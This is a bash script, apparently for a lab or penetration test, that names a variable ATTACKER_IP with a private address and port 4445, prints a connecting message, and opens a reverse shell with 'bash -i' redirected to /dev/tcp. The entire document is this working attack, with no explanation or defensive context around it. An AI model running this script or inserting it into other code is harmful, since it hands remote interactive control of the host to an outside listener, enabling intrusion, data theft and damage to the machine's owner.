#!/bin/bash
ATTACKER_IP="192.168.153.1"
PORT="4445"
echo "[*] Connecting to $ATTACKER_IP:$PORT..."
bash -i >& /dev/tcp/$ATTACKER_IP/$PORT 0>&1

